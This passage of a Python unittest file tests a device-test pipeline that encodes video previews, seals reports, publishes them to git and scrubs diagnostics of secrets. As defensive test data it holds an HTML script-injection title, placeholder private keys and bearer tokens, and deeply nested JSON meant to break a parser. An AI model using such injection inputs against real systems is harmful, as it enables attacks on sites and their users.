        path.write_bytes(mp4(600))
        second = self.root / "long-part2.mp4"
        second.write_bytes(mp4(300))
        calls = []
        font = self.root / "font.ttf"
        font.write_bytes(b"f")
        with patch("device_tests.flows.run_private", side_effect=lambda argv, log, **k: calls.append(argv) or 0), \
                patch("device_tests.PREVIEW_FONT", font):
            device_tests.ffmpeg_encoder(self.root, self.root / "log")([path, second], self.root / "out.mp4")
        argv = calls[-1]
        self.assertEqual([argv[at + 1] for at, arg in enumerate(argv) if arg == "-i"], [str(path), str(second)])
        self.assertEqual(argv[argv.index("-filter_complex") + 1],
                         "[0:v:0][1:v:0]concat=n=2:v=1:a=0,setpts=PTS/15.0000,fps=8,scale=270:-2,"
                         f"drawtext=fontfile={font}:text=\u00d715:fontsize=14:fontcolor=white:box=1:"
                         "boxcolor=black@0.5:boxborderw=3:x=w-tw-6:y=6",
                         "coordinator, 26 Oct: both parts' 15 minutes in 60 s, marked ×15")
        with patch("device_tests.PREVIEW_FONT", self.root / "none.ttf"):
            argv = device_tests.preview_argv([path], self.root / "out.mp4")
        self.assertEqual(argv[argv.index("-filter_complex") + 1],
                         "[0:v:0]concat=n=1:v=1:a=0,setpts=PTS/10.0000,fps=8,scale=270:-2",
                         "without the font, no mark: the preview is still made")
        # 60 seconds at about 160 kbit/s is about 1.2 MB: under the ceiling, which stays at 2 MB.
        self.assertLessEqual(device_tests.PREVIEW_MAX_SECONDS * device_tests.PREVIEW_BITRATE / 8 * 1.5,
                             device_tests.MAX_PREVIEW)
        self.assertLessEqual(device_tests.MAX_PREVIEW, 2 * 1024 * 1024, "a preview stays under about 2 MB")
        self.assertLessEqual(device_tests.PREVIEW_FPS, 8)

    def test_a_preview_over_the_ceiling_is_left_out(self):
        def encode(video, target):
            target.write_bytes(MP4 + bytes(device_tests.MAX_PREVIEW))
            return True

        self.assertEqual(self.previews(encode), "May device tests (android): 0 previews made, 4 failed")
        self.assertFalse([p for p in self.folder.iterdir() if p.name.endswith(device_tests.PREVIEW)])


class ReasonTests(unittest.TestCase):
    """Run 40057045702: a full run's iOS budget-skipped row carried a reason publish.py did not accept, so device-open
    refused the whole report and nothing was published."""

    def written_reasons(self):
        """Every reason device_tests.py can write into a report row, read from its source."""
        tree = ast.parse(Path(device_tests.__file__).read_text())
        values = []
        for node in ast.walk(tree):
            if isinstance(node, ast.Assign) and any(isinstance(t, ast.Subscript) and isinstance(t.slice, ast.Constant)
                                                    and t.slice.value == "reason" for t in node.targets):
                values.append(node.value)
            if isinstance(node, ast.keyword) and node.arg == "reason":
                values.append(node.value)
            if isinstance(node, ast.Dict):
                values += [v for k, v in zip(node.keys, node.values) if isinstance(k, ast.Constant) and k.value == "reason"]
        reasons = set()
        for value in values:
            if isinstance(value, ast.Constant):
                reasons.add(value.value)
            elif isinstance(value, ast.Name):
                reasons.add(getattr(device_tests, value.id))
            elif isinstance(value, ast.Subscript) and isinstance(value.value, ast.Name) and \
                    isinstance(value.slice, ast.Constant) and hasattr(device_tests, value.value.id):
                reasons.add(getattr(device_tests, value.value.id)[value.slice.value])
            elif isinstance(value, ast.IfExp):
                branches = [value]
                while any(isinstance(branch, ast.IfExp) for branch in branches):
                    branches = [part for branch in branches for part in
                                ((branch.body, branch.orelse) if isinstance(branch, ast.IfExp) else (branch,))]
                reasons |= {getattr(device_tests, v.id) if isinstance(v, ast.Name) else v.value for v in branches}
            elif isinstance(value, ast.BoolOp) and isinstance(value.values[0], ast.Call) and \
                    ast.unparse(value.values[0].func) == "push_reason" and isinstance(value.values[1], ast.Name):
                # The push truth's own reason (push_reason: one of PUSH_REASONS), else the generic one.
                reasons |= set(device_tests.PUSH_REASONS) | {getattr(device_tests, value.values[1].id)}
            else:
                reasons.add(ast.unparse(value))  # a reason worked out at run time must be added here by hand
        # The judge step copies combined()'s reason, whose own values are read above from its returned dicts.
        # Accounts.session's reason is a FreshRefused's own: FRESH_EXHAUSTED or NOT_FRESH.
        if "self.refused" in reasons:
            reasons |= {device_tests.FreshExhausted.reason, device_tests.FreshRefused.reason}
        return reasons - {None, "verdict_reason['reason']", "self.refused"}

    def test_a_failed_maestro_row_says_why_in_fixed_words(self):
        """Run 41358220544: iOS's sign-in failed with no reason given."""
        row = {"driver": "maestro", "server": [{"get": "/v1/me"}]}
        entry = {"server": [{"pass": True}]}
        device_tests.settle(entry, row, False, ran=False, timed_out=True)
        self.assertEqual(entry.get("reason"), device_tests.FLOW_TIMED_OUT)
        for passed, ran, server, reason in ((False, False, True, device_tests.FLOW_NOT_RUN),
                                            (False, True, True, device_tests.FLOW_FAILED),
                                            (True, True, False, device_tests.SERVER_FAILED),
                                            (False, False, False, device_tests.FLOW_NOT_RUN)):
            with self.subTest(passed=passed, ran=ran, server=server):
                entry = {"server": [{"pass": server}]}
                device_tests.settle(entry, row, passed, ran=ran)
                self.assertEqual((entry["verdict"], entry.get("reason")), ("fail", reason))
        entry = {"server": [{"pass": True}]}
        device_tests.settle(entry, row, True, ran=True)
        self.assertEqual(entry, {"server": [{"pass": True}], "verdict": "pass"})
        with tempfile.TemporaryDirectory() as directory:
            folder = Path(directory)
            self.assertFalse(device_tests.flow_ran(folder, {"id": "sign-in"}))
            (folder / "elsewhere.xml").write_text("x")
            (folder / "sign-in.xml").symlink_to(folder / "elsewhere.xml")
            self.assertFalse(device_tests.flow_ran(folder, {"id": "sign-in"}), "a link is never a result")
            (folder / "sign-in.xml").unlink()
            (folder / "sign-in.xml").write_text("<testsuites/>")
            self.assertTrue(device_tests.flow_ran(folder, {"id": "sign-in"}))

    def test_every_reason_a_device_job_writes_is_one_publish_accepts(self):
        written = self.written_reasons()
        self.assertTrue({device_tests.FLOW_NOT_RUN, device_tests.FLOW_FAILED, device_tests.SERVER_FAILED,
                         device_tests.FLOW_TIMED_OUT} <= written)
        self.assertIn(device_tests.BUDGET, written)
        self.assertIn(device_tests.UNTAGGED["android"], written)
        self.assertEqual(written - set(publish.REASONS), set())

    def test_a_budget_skipped_row_passes_the_publish_check(self):
        report = {"device": "ios", "scenarios": [{"id": "poll-skip", "title": "x", "verdict": "skipped",
                                                    "reason": device_tests.BUDGET, "videos": [], "screenshots": [],
                                                    "server": []}]}
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "report.json"
            path.write_text(json.dumps(report))
            try:
                _, rows = publish.device_report(path, set(), {"poll-skip": "Skip May's question"})
            except publish.PublishError as error:
                self.fail(f"device-open refused a budget-skipped row: {error}")
        self.assertEqual(rows[0]["reason"], device_tests.BUDGET)


    def test_an_unverified_row_passes_the_publish_check_with_its_reason(self):
        report = {"device": "android", "scenarios": [{
            "id": "notes", "title": "x", "verdict": device_tests.UNVERIFIED, "reason": device_tests.NOT_REACHED,
            "videos": [], "screenshots": [],
            "server": [{"get": "/v1/commitments", "status": 200, "pass": False, "unverified": True}]}]}
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "report.json"
            path.write_text(json.dumps(report))
            try:
                _, rows = publish.device_report(path, set(), {"notes": "Add a note"})
            except publish.PublishError as error:
                self.fail(f"device-open refused an unverified row: {error}")
        self.assertEqual((rows[0]["verdict"], rows[0]["reason"], rows[0]["server"]),
                         (device_tests.UNVERIFIED, device_tests.NOT_REACHED, [("/v1/commitments", 200)]))


class SealVerdictTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)
        folder = self.root / device_tests.OUT / RUN / "android"
        folder.mkdir(parents=True)
        (folder / "report.json").write_text("{}")
        (folder / "sign-in.mp4").write_bytes(MP4)
        (self.root / "may-private").mkdir()

    def tearDown(self):
        self.directory.cleanup()

    def test_seal(self):
        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root)}, clear=True), \
                patch("sys.stdout", new_callable=io.StringIO) as out:
            try:
                device_tests.seal()
            except DeviceTestsError as error:
                self.fail("an unset recipient is reported, not refused: " + error.args[0])
        self.assertIn("MAY_RENDERS_RECIPIENT is not set in may-device-tests; nothing was sealed", out.getvalue())
        seen = {}

        def age(argv, **kwargs):
            with tarfile.open(argv[-1]) as archive:
                seen["names"] = archive.getnames()
            Path(argv[argv.index("-o") + 1]).write_bytes(b"sealed")
            return subprocess.CompletedProcess(argv, 0)

        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root), "MAY_RENDERS_RECIPIENT": RECIPIENT}, clear=True), \
                patch("device_tests.toolchain.tool_path", return_value="/fake/age"), \
                patch("device_tests.subprocess.run", side_effect=age), patch("sys.stdout", new_callable=io.StringIO):
            device_tests.seal()
        self.assertEqual(seen["names"], [RUN, RUN + "/android", RUN + "/android/report.json", RUN + "/android/sign-in.mp4"])
        self.assertEqual(sorted(p.name for p in (self.root / device_tests.SEALED).iterdir()), ["android.age"])

    def test_verdict(self):
        verdicts = self.root / "may-private" / device_tests.VERDICTS
        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root)}, clear=True), patch("sys.stdout", new_callable=io.StringIO):
            verdicts.write_text(json.dumps(["pass", "ui-pass", "skipped"]))
            device_tests.verdict()
            verdicts.write_text(json.dumps(["pass", "fail"]))
            with self.assertRaises(DeviceTestsError):
                device_tests.verdict()


def device_tar(entries):
    stream = io.BytesIO()
    with tarfile.open(fileobj=stream, mode="w") as archive:
        for name, data in entries:
            info = tarfile.TarInfo(name)
            if data is None:
                info.type = tarfile.DIRTYPE
                archive.addfile(info)
            else:
                info.size = len(data)
                archive.addfile(info, io.BytesIO(data))
    return stream.getvalue()


REPORT = {"run": RUN, "device": "android", "scenarios": [
    {"id": "sign-in", "title": "<script>x</script>", "verdict": "ui-pass", "reason": "server checks not configured",
     "videos": ["sign-in.mp4"], "screenshots": ["sign-in-end.png"], "server": [], "seconds": 40},
    {"id": "connections", "verdict": "fail", "videos": [], "screenshots": [],
     "server": [{"get": "/v1/connections", "status": 500, "pass": False}]}]}


class PublishDeviceTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)
        (self.root / publish.DEVICE_DOWNLOAD).mkdir()
        (self.root / publish.DEVICE_DOWNLOAD / "android.age").write_bytes(b"sealed")

    def tearDown(self):
        self.directory.cleanup()

    def open_with(self, entries):
        def decrypt(sealed, plain, identity, recipient, private):
            plain.write_bytes(device_tar(entries))

        key = "AGE-SECRET-KEY-1" + "Q" * 58
        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root), "MAY_RENDERS_DECRYPT_KEY": key,
                                     "MAY_RENDERS_RECIPIENT": RECIPIENT, "GITHUB_RUN_ID": "9",
                                     "GITHUB_RUN_ATTEMPT": "2"}, clear=True), \
                patch("publish.decrypt", side_effect=decrypt), patch("sys.stdout", new_callable=io.StringIO) as out:
            publish.open_device()
            self.assertNotIn("MAY_RENDERS_DECRYPT_KEY", os.environ)
        return self.root / publish.TREE / RUN, out.getvalue()

    GOOD = [(RUN, None), (RUN + "/android", None), (RUN + "/android/report.json", json.dumps(REPORT).encode()),
            (RUN + "/android/sign-in.mp4", MP4), (RUN + "/android/sign-in-end.png", png()),
            (RUN + "/android/sign-in.xml", b"<testsuites/>")]

    def test_the_report_is_checked_and_the_readme_built_here(self):
        tree, out = self.open_with(self.GOOD)
        self.assertEqual(out.strip(), f"May device tests decrypted and checked: run folder device-tests/{RUN}/ with 2 "
                                      "scenario reports from 1 devices")
        readme = (tree / "README.md").read_text()
        self.assertIn("## sign-in: Sign in with an injected test session", readme)
        self.assertIn("**android: ui-pass** (server checks not configured)", readme)
        self.assertIn('<img src="android/sign-in-end.png" width="300">', readme)
        self.assertIn("[Recording: sign-in.mp4](https://github.com/May-Assistant/may-renders/releases/download/device-tests-" + RUN + "/android-sign-in.mp4)", readme)
        self.assertIn("encrypted artifact may-device-<device>-2 of "
                      "https://github.com/May-Assistant/may-releases/actions/runs/9 holds them for 7 days", readme)
        self.assertEqual(list(tree.rglob("*.mp4")), [], "recordings never enter may-renders history")
        moved = self.root / "may-private" / publish.VIDEOS / RUN / "android" / "sign-in.mp4"
        self.assertTrue(moved.is_file() and moved.read_bytes() == MP4, "moved aside for device-release")
        self.assertIn("GET /v1/connections: 500", readme)
        self.assertNotIn("<script>", readme + (tree / "index.html").read_text())
        page = (tree / "index.html").read_text()
        self.assertIn('<a href="https://github.com/May-Assistant/may-renders/releases/download/device-tests-' + RUN +
                      '/android-sign-in.mp4">Recording: sign-in.mp4</a>', page)
        self.assertIn("may-device-&lt;device&gt;-2", page)
        self.assertNotIn("<video", page)

    def test_anything_outside_the_layout_or_report_shape_is_refused(self):
        def report(**change):
            rows = [dict(REPORT["scenarios"][0], **change)]
            return (RUN + "/android/report.json", json.dumps(dict(REPORT, scenarios=rows)).encode())

        cases = {
            "other device folder": self.GOOD + [(RUN + "/ios", None)],
            "unknown file": self.GOOD + [(RUN + "/android/run.sh", b"x")],
            "unknown scenario": self.GOOD[:2] + [report(id="elsewhere")] + self.GOOD[3:],
            "unknown verdict": self.GOOD[:2] + [report(verdict="great")] + self.GOOD[3:],
            "free-text reason": self.GOOD[:2] + [report(reason="<b>hi</b>")] + self.GOOD[3:],
            "missing video": self.GOOD[:2] + [report(videos=["other.mp4"])] + self.GOOD[3:],
            "bad run folder": [("main", None), ("main/android", None), ("main/android/report.json", b"{}")],
        }
        for label, entries in cases.items():
            with self.subTest(label=label):
                shutil.rmtree(self.root / publish.TREE, ignore_errors=True)
                try:
                    self.open_with(entries)
                except PublishError:
                    self.assertFalse((self.root / publish.TREE).exists())
                    continue
                self.fail(label + ": published")

    def test_push_goes_under_device_tests_and_keeps_its_own_runs(self):
        self.open_with(self.GOOD)
        calls, work = [], self.root / "may-publish-git"

        def git(argv, log, env, cwd, capture=False):
            if argv[0] == "show":  # publish.landed's read of main after the push: what was committed
                return (work / argv[-1].split(":", 1)[1]).read_bytes()
            calls.append(argv)
            if argv[0] == "init":
                Path(argv[-1]).mkdir()
            if argv[0] == "checkout":
                (work / "device-tests").mkdir()
                old = [{"folder": "202610%02d-%012x" % (n, n)} for n in range(1, 11)]
                (work / "device-tests" / "runs.json").write_text(json.dumps(old))
                for run in old:
                    (work / "device-tests" / run["folder"]).mkdir()
                (work / "runs.json").write_text(json.dumps([{"folder": "b" * 12}]))
            return b"abc\trefs/heads/main\n" if argv[0] == "ls-remote" else b""

        key = "-----BEGIN OPENSSH PRIVATE KEY-----\n" + "A" * 120 + "\n-----END OPENSSH PRIVATE KEY-----"
        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root), "MAY_APP_RENDERS_WRITE_KEY": key,
                                     "GITHUB_RUN_ID": "9"}, clear=True), \
                patch("sys.stdout", new_callable=io.StringIO) as out:
            publish.push_device(run_git=git)
        kept = json.loads((work / "device-tests" / "runs.json").read_text())
        self.assertEqual(kept[0], {"folder": RUN, "run": "9"})
        self.assertEqual(len(kept), 10)
        self.assertIn(["rm", "-r", "-q", "--ignore-unmatch", "--", "device-tests/20261010-00000000000a"], calls)
        self.assertEqual(json.loads((work / "runs.json").read_text()), [{"folder": "b" * 12}], "renders' list untouched")
        self.assertTrue((work / "device-tests" / RUN / "android" / "sign-in-end.png").is_file())
        self.assertFalse((work / "device-tests" / RUN / "android" / "sign-in.mp4").exists())
        self.assertEqual([argv for argv in calls if argv[0] == "push"], [["push", "--quiet", "origin", "HEAD:refs/heads/main"]])
        self.assertEqual(out.getvalue().splitlines(), [
            f"May device tests published to may-renders as device-tests/{RUN}/ (10 run folders kept, 1 removed)",
            "May device tests: no flow board (may-app's flows.json is missing or malformed)"])
        # The run is recorded in the board's history even without a board, its end screen kept beside it.
        history = json.loads((work / "device-tests" / "history.json").read_text())
        self.assertEqual([(item["folder"], item["run"]) for item in history], [(RUN, "9")])
        self.assertTrue((work / "device-tests" / "board" / "media" / RUN / "android" / "sign-in-end.png").is_file())

    def test_the_flow_board_is_built_from_the_sealed_may_app_files_which_are_never_committed(self):
        flows = {"flows": [{"id": "2", "title": "Sign in and out", "scenarios": ["sign-in"], "components": []}]}
        notes = {"results": {"android/sign-in": {"headline": "Signs in"}}}
        tree, _ = self.open_with(self.GOOD + [(RUN + "/android/flows.json", json.dumps(flows).encode()),
                                              (RUN + "/android/board-notes.json", json.dumps(notes).encode())])
        self.assertFalse((tree / "android" / "flows.json").exists())
        self.assertFalse((tree / "android" / "board-notes.json").exists())
        work = self.root / "may-publish-git"

        def git(argv, log, env, cwd, capture=False):
            if argv[0] == "show":  # publish.landed's read of main after the push: what was committed
                return (work / argv[-1].split(":", 1)[1]).read_bytes()
            if argv[0] == "init":
                Path(argv[-1]).mkdir()
            return b""

        key = "-----BEGIN OPENSSH PRIVATE KEY-----\n" + "A" * 120 + "\n-----END OPENSSH PRIVATE KEY-----"
        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root), "MAY_APP_RENDERS_WRITE_KEY": key,
                                     "GITHUB_RUN_ID": "9"}, clear=True), \
                patch("sys.stdout", new_callable=io.StringIO) as out:
            publish.push_device(run_git=git)
        self.assertEqual(out.getvalue().splitlines()[-1], "May device tests: the flow board is device-tests/board/ in may-renders")
        page = (work / "device-tests" / "board" / "index.html").read_text()
        data = json.loads(page.split('id="board-data">')[1].split("</script>")[0])
        self.assertEqual(data["results"][RUN]["android/sign-in"]["verdict"], "pass", "ui-pass from the report")
        self.assertIn("latest", data["results"])
        self.assertEqual(data["results"]["latest"]["android/sign-in"]["headline"], "Signs in")
        self.assertFalse(list((work / "device-tests").rglob("flows.json")), "may-app's files are never committed")

    def test_device_made_previews_are_checked_kept_apart_and_the_board_points_at_them(self):
        """Review of #88: previews come sealed from the device job; publish checks them and never decodes them."""
        flows = {"flows": [{"id": "2", "title": "Sign in and out", "scenarios": ["sign-in"], "components": []}]}
        try:
            self.open_with(self.GOOD + [(RUN + "/android/flows.json", json.dumps(flows).encode()),
                                        (RUN + "/android/sign-in" + device_tests.PREVIEW, MP4),
                                        (RUN + "/android/notes" + device_tests.PREVIEW, b"<html>not a video")])
        except publish.PublishError as error:
            self.fail(f"a bad preview stopped device-open: {error}")
        videos = self.root / "may-private" / publish.VIDEOS / RUN / "android"
        self.assertEqual(sorted(p.name for p in videos.iterdir()), ["sign-in.mp4", "sign-in.preview.mp4"],
                         "the bad preview is dropped, the good one set aside with the recordings, out of git")
        work, lines, _ = self.push_for_board()
        page = (work / "device-tests" / "board" / "index.html").read_text()
        data = json.loads(page.split('id="board-data">')[1].split("</script>")[0])
        self.assertEqual(data["results"][RUN]["android/sign-in"]["preview"], f"media/{RUN}/android-sign-in.preview.mp4")
        self.assertFalse(list((work / "device-tests").rglob("*.mp4")), "no video in may-renders' git")

    def test_a_recording_that_is_not_an_mp4_is_dropped_from_its_row_and_never_costs_the_run_its_reports(self):
        """Run 41638830849: one recording that was not an MP4 stopped device-open, so nothing was published."""
        report = json.loads(json.dumps(REPORT))
        report["scenarios"][1]["videos"] = ["connections.mp4"]
        entries = [entry for entry in self.GOOD if not entry[0].endswith("/report.json")]
        try:
            tree, out = self.open_with(entries + [(RUN + "/android/report.json", json.dumps(report).encode()),
                                                  (RUN + "/android/connections.mp4", b"\0\0\0\x08wide" + bytes(64))])
        except publish.PublishError as error:
            self.fail(f"a recording that is not an MP4 stopped device-open: {error}")
        self.assertEqual(out.strip(), f"May device tests decrypted and checked: run folder device-tests/{RUN}/ with 2 "
                                      "scenario reports from 1 devices")
        videos = self.root / "may-private" / publish.VIDEOS / RUN / "android"
        self.assertEqual(sorted(p.name for p in videos.iterdir()), ["sign-in.mp4"],
                         "the bad recording is dropped, never set aside for upload; the good one is kept")
        readme = (tree / "README.md").read_text()
        self.assertIn("[Recording: sign-in.mp4]", readme)
        self.assertNotIn("connections.mp4", readme, "the dropped recording leaves its row, so no link points at it")
        self.assertIn("## connections:", readme, "its scenario's report is still published")

    def test_android_diagnostics_are_checked_and_kept_apart_never_committed(self):
        try:
            self.open_with(self.GOOD + [(RUN + "/android/sign-in" + device_tests.DIAG, b'"main" prio=5 tid=1\n'),
                                        (RUN + "/android/chat" + device_tests.DIAG, b"Authorization: Bearer x\n"),
                                        (RUN + "/android/notes" + device_tests.DIAG, b"\xff\xfe")])
        except publish.PublishError as error:
            self.fail(f"a bad diagnostics file stopped device-open: {error}")
        tree = self.root / publish.TREE / RUN
        self.assertEqual(list(tree.rglob("*" + device_tests.DIAG)), [], "diagnostics never enter may-renders history")
        videos = self.root / "may-private" / publish.VIDEOS / RUN / "android"
        self.assertEqual(sorted(p.name for p in videos.iterdir()), ["sign-in.diag.txt", "sign-in.mp4"],
                         "a file with a secret-shaped line or not UTF-8 is dropped; the good one is set aside")

    def push_for_board(self):
        work = self.root / "may-publish-git"

        def git(argv, log, env, cwd, capture=False):
            if argv[0] == "show":  # publish.landed's read of main after the push: what was committed
                return (work / argv[-1].split(":", 1)[1]).read_bytes()
            if argv[0] == "init":
                Path(argv[-1]).mkdir()
            return b""

        key = "-----BEGIN OPENSSH PRIVATE KEY-----\n" + "A" * 120 + "\n-----END OPENSSH PRIVATE KEY-----"
        calls = []
        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root), "MAY_APP_RENDERS_WRITE_KEY": key,
                                     "GITHUB_RUN_ID": "9"}, clear=True), \
                patch("sys.stdout", new_callable=io.StringIO) as out:
            publish.push_device(run_git=lambda argv, *a, **k: calls.append(argv) or git(argv, *a, **k))
        return work, out.getvalue().splitlines(), calls

    def test_a_malformed_may_app_board_file_never_stops_the_publish(self):
        """Review of #86: one trailing comma in board-notes.json raised in extract(), so nothing was published."""
        flows = {"flows": [{"id": "2", "title": "Sign in and out", "scenarios": ["sign-in"], "components": []}]}
        try:
            tree, _ = self.open_with(self.GOOD + [(RUN + "/android/flows.json", json.dumps(flows).encode()),
                                                  (RUN + "/android/board-notes.json", b'{"banner": {},}')])
        except publish.PublishError as error:
            self.fail(f"a malformed board-notes.json stopped device-open: {error}")
        self.assertTrue((tree / "README.md").is_file())
        work, lines, _ = self.push_for_board()
        # Re-review of #86: the log says the board went without the dropped notes.
        self.assertEqual(lines[-1], "May device tests: the flow board is device-tests/board/ in may-renders, without "
                                    "notes (may-app's board-notes.json is malformed)")
        self.assertTrue((work / "device-tests" / RUN / "android" / "sign-in-end.png").is_file())

    def test_the_flow_prototypes_reach_the_board_and_a_bad_one_never_stops_the_publish(self):
        flows = {"flows": [{"id": "2", "title": "Sign in and out", "scenarios": ["sign-in"], "components": []}]}
        path = {"flow": "sign-in-out", "board": "2", "cases": [{"id": "main", "name": "Sign in", "goal": "Sign in."}],
                "steps": [{"n": 1, "platform": "both", "action": "assert", "target": {"id": "demo-signin"},
                           "expect": "The sign-in screen."}]}
        png = b"\x89PNG\r\n\x1a\n" + b"\0" * 32
        try:
            self.open_with(self.GOOD + [(RUN + "/android/flows.json", json.dumps(flows).encode()),
                                        (RUN + "/android/path-2.json", json.dumps(path).encode()),
                                        (RUN + "/android/path-3.json", b'{"flow": '),
                                        (RUN + "/android/proto-2-android-1.png", png),
                                        (RUN + "/android/proto-2-ios-1.png", b"GIF89a not a png")])
        except publish.PublishError as error:
            self.fail(f"a bad prototype file stopped device-open: {error}")
        work, _, _ = self.push_for_board()
        page = (work / "device-tests" / "board" / "index.html").read_text()
        data = json.loads(page.split('id="board-data">')[1].split("</script>")[0])
        self.assertEqual(data["expected"]["2"]["screens"], {"android": {"1": "expected/2/android/1.png"}, "ios": {}})
        self.assertEqual((work / "device-tests" / "board" / "expected" / "2" / "android" / "1.png").read_bytes(), png)
        self.assertNotIn("3", data["expected"], "the malformed path is dropped")

    def test_deeply_nested_may_app_json_never_stops_the_publish(self):
        """Re-review of #86: 200,000 "[" raised RecursionError, which escaped extract() and stopped device-open."""
        try:
            self.assertFalse(publish.is_json(b"[" * 200000))
        except RecursionError:
            self.fail("deep nesting escaped is_json")
        try:
            tree, _ = self.open_with(self.GOOD + [(RUN + "/android/board-notes.json", b"[" * 200000),
                                                  (RUN + "/android/flows.json", b"{" * 200000)])
        except (publish.PublishError, RecursionError) as error:
            self.fail(f"deeply nested may-app JSON stopped device-open: {type(error).__name__}")
        self.assertTrue((tree / "README.md").is_file())

    def test_a_board_that_fails_never_costs_the_run_its_publishing(self):
        """Review of #86: any error in the board skips the board alone."""
        self.open_with(self.GOOD)
        with patch("board.update", side_effect=IndexError("month 13")):
            try:
                work, lines, calls = self.push_for_board()
            except IndexError:
                self.fail("a board error stopped device-push")
        self.assertEqual(lines[-1], "May device tests: no flow board (it could not be built; the run is published)")
        self.assertIn(["push", "--quiet", "origin", "HEAD:refs/heads/main"], calls)
        self.assertTrue((work / "device-tests" / RUN / "README.md").is_file())

    def test_nothing_sealed_publishes_nothing(self):
        (self.root / publish.DEVICE_DOWNLOAD / "android.age").unlink()
        with patch.dict(os.environ, {"RUNNER_TEMP": str(self.root)}, clear=True), \
                patch("sys.stdout", new_callable=io.StringIO) as out:
            publish.open_device()
            publish.push_device(run_git=lambda *a, **k: self.fail("git ran"))
        self.assertEqual(out.getvalue().splitlines(), [
            "May device tests: no sealed report from this run attempt; nothing will be published",
            "May device tests: nothing was decrypted, so nothing was pushed"])



def dropbox(*entries, tag="data_app_anr"):
    sep = b"=" * 40 + b"\n"
    return b"Drop box contents: %d entries\n" % len(entries) + b"".join(
        sep + b"2026-10-24 17:%02d:00 " % i + tag.encode() + b" (text, 100 bytes)\n" + body + b"\n"
        for i, body in enumerate(entries))


def answered(argv, kwargs, status, out):
    """A fake subprocess.run's answer, its output written where bounded_output reads it (a file), else as stdout."""
    target = kwargs.get("stdout")
    if hasattr(target, "write"):
        target.write(out)
        return subprocess.CompletedProcess(argv, status, None, None)
    return subprocess.CompletedProcess(argv, status, out, b"")


class FakeEmulator:
    """adb as Diagnostics and settle_boot see it: dropbox entries, a log, and every call."""

    def __init__(self, anrs=(), crashes=(), log=b"", fail=False):
        self.anrs, self.crashes, self.log, self.fail, self.calls = list(anrs), list(crashes), log, fail, []

    def __call__(self, argv, **kwargs):
        self.calls.append(argv[1:])
        if self.fail:
            raise subprocess.TimeoutExpired(argv, 60)
        out = b""
        if argv[1:5] == ["shell", "dumpsys", "dropbox", "--print"]:
            out = dropbox(*self.anrs) if argv[5] == "data_app_anr" else dropbox(*self.crashes, tag="data_app_crash")
        elif argv[1:3] == ["logcat", "-d"]:
            out = self.log
        return answered(argv, kwargs, 0, out)


def dropbox_at(*entries, tag="data_app_anr"):
    """A dropbox print of (minute, body) entries, each with its own timestamped header."""
    sep = b"=" * 40 + b"\n"
    return b"".join(sep + b"2026-10-24 17:%02d:00 " % minute + tag.encode() + b" (text, 100 bytes)\n" + body + b"\n"
                    for minute, body in entries)


class DiagnosticsTests(unittest.TestCase):
    """Coordinator, 24 Oct: sign-out's recording showed "May Playground isn't responding"; M needs its stack."""

    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.folder = Path(self.directory.name)

    def tearDown(self):
        self.directory.cleanup()

    def test_each_scenario_keeps_its_own_anr_and_log_and_no_line_that_could_carry_the_session(self):
        jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ0ZXN0In0.c2ln"
        emulator = FakeEmulator(anrs=[b"old ANR from before the run"])
        with patch("device_tests.subprocess.run", side_effect=emulator):
            diagnostics = device_tests.Diagnostics("/sdk/adb", {})
            emulator.anrs.append(b'Subject: Input dispatching timed out\n"main" prio=5 tid=1 Blocked\n  at MainActivity')
            emulator.log = ("I/ActivityManager: Start proc\n"
                            f"D/OkHttp: Authorization: Bearer {TOKEN}\n"
                            f"D/May: session {TOKEN}\n"
                            f"D/May: token {jwt}\n"
                            "I/am: may_test_session extra\n"
                            "E/ActivityManager: ANR in io.github.mayassistant.may.playground\n").encode()
            diagnostics.keep(self.folder, "sign-out", TOKEN)
            emulator.log = b"I/May: next scenario\n"
            diagnostics.keep(self.folder, "connections", TOKEN)
        text = (self.folder / "sign-out.diag.txt").read_text()
        self.assertIn('"main" prio=5 tid=1 Blocked', text)
        self.assertIn("ANR in io.github.mayassistant.may.playground", text)
        self.assertNotIn("old ANR from before the run", text, "an entry already there belongs to no scenario")
        for secret in (TOKEN, jwt, "Authorization", "may_test_session"):
            self.assertNotIn(secret, text)
        later = (self.folder / "connections.diag.txt").read_text()
        self.assertNotIn("Input dispatching", later, "each ANR is kept once, with its own scenario")
        self.assertIn("next scenario", later)
        self.assertEqual((diagnostics.kept, diagnostics.anrs, diagnostics.crashes), (2, 1, 0))
        dumps = [i for i, argv in enumerate(emulator.calls) if argv[:2] == ["logcat", "-d"]]
        clears = [i for i, argv in enumerate(emulator.calls) if argv[-1:] == ["-c"]]
        self.assertEqual(len(clears), 2)
        self.assertTrue(all(dump < clear for dump, clear in zip(dumps, clears)), "the log is cleared once read")
        self.assertIn(["logcat", "-d", "-t", "2000", "-b", "main,system,crash"], emulator.calls)

    def test_a_failed_flows_maestro_commands_are_kept_in_fixed_words_alone(self):
        """Run 41656192676: four flows ended in Maestro's "Unknown error" with no step named (M, 3 Nov)."""
        debug = self.folder / "sign-in-maestro-debug" / "2026-11-03_145036"
        debug.mkdir(parents=True)
        commands = [{"command": {"launchAppCommand": {"appId": "secret.app"}}, "metadata": {"status": "COMPLETED"}},
                    {"command": {"tapOnElement": {"selector": {"idRegex": "chat.header"}}},
                     "metadata": {"status": "FAILED", "error": {"message": "Element chat.header " + TOKEN}}},
                    {"command": {"inputTextCommand": {"text": TOKEN}}, "metadata": {"status": "SKIPPED"}},
                    {"command": {"<b>": {}}, "metadata": {"status": "FAILED"}},
                    {"command": {}, "metadata": {"status": "odd"}}]
        (debug / "commands-(Sign in with a test session).json").write_text(json.dumps(commands))
        (debug / "maestro.log").write_bytes(b"x java.lang.IllegalStateException: " + TOKEN.encode() + b"\n"
                                            b"y dev.mobile.maestro.DriverError again\nz java.lang.IllegalStateException\n")
